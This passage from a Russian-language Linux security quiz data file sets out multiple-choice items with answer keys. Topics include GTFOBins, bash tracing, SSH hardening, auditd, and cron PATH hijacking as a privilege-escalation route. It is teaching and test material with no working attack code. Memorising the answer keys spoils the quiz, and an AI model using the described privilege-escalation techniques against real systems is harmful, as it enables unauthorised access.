      options: ['GTFOBins', 'LOLBAS', 'PayloadsAllTheThings', 'MITRE ATT&CK'],
      correctIndex: 0,
      explanation: 'GTFOBins содержит проверенные векторы побега из сотен стандартных бинарников Unix.',
      topicTags: ['gtfobins', 'privilege-escalation']
    },
    {
      id: 'q11_12',
      question: 'Какой ключ запуска Bash включает режим трассировки выполнения команд (вывод команд с подставленными аргументами)?',
      options: ['-x', '-e', '-u', '-v'],
      correctIndex: 0,
      explanation: 'bash -x (xtrace) выводит каждую команду с аргументами перед исполнением, что незаменимо при анализе малвари.',
      topicTags: ['bash', 'debugging']
    },
    {
      id: 'q11_13',
      question: 'Какая конфигурация в /etc/ssh/sshd_config полностью исключает риски перебора паролей пользователей по SSH?',
      options: [
        'PasswordAuthentication no',
        'PermitRootLogin yes',
        'MaxAuthTries 10',
        'X11Forwarding yes'
      ],
      correctIndex: 0,
      explanation: 'PasswordAuthentication no отключает интерактивный ввод пароля, требуя криптографические ключи.',
      topicTags: ['ssh', 'hardening']
    },
    {
      id: 'q11_14',
      question: 'Какая подсистема ядра Linux отвечает за перехват и аудит системных вызовов (syscalls) по правилам auditctl?',
      options: ['auditd', 'iptables', 'systemd-journald', 'apparmor'],
      correctIndex: 0,
      explanation: 'auditd через интерфейс ядра регистрирует системные вызовы execve, openat, chmod согласно правилам.',
      topicTags: ['auditd', 'siem', 'monitoring']
    },
    {
      id: 'q11_15',
      question: 'Какая атака возможна, если задача cron запускается от root и вызывает команду без указания абсолютного пути при небезопасном PATH?',
      options: [
        'PATH Hijacking (подмена вызываемого бинарника в каталоге, предшествующем системным)',
        'ARP Cache Poisoning',
        'Pass-the-Hash',
        'DNS Amplification'
      ],
      correctIndex: 0,
      explanation: 'Если в PATH каталог атакующего стоит раньше системных (/usr/bin), исполняется вредоносный бинарник с тем же именем.',
      topicTags: ['cron', 'path-hijacking', 'privilege-escalation']
    }
  ]
};
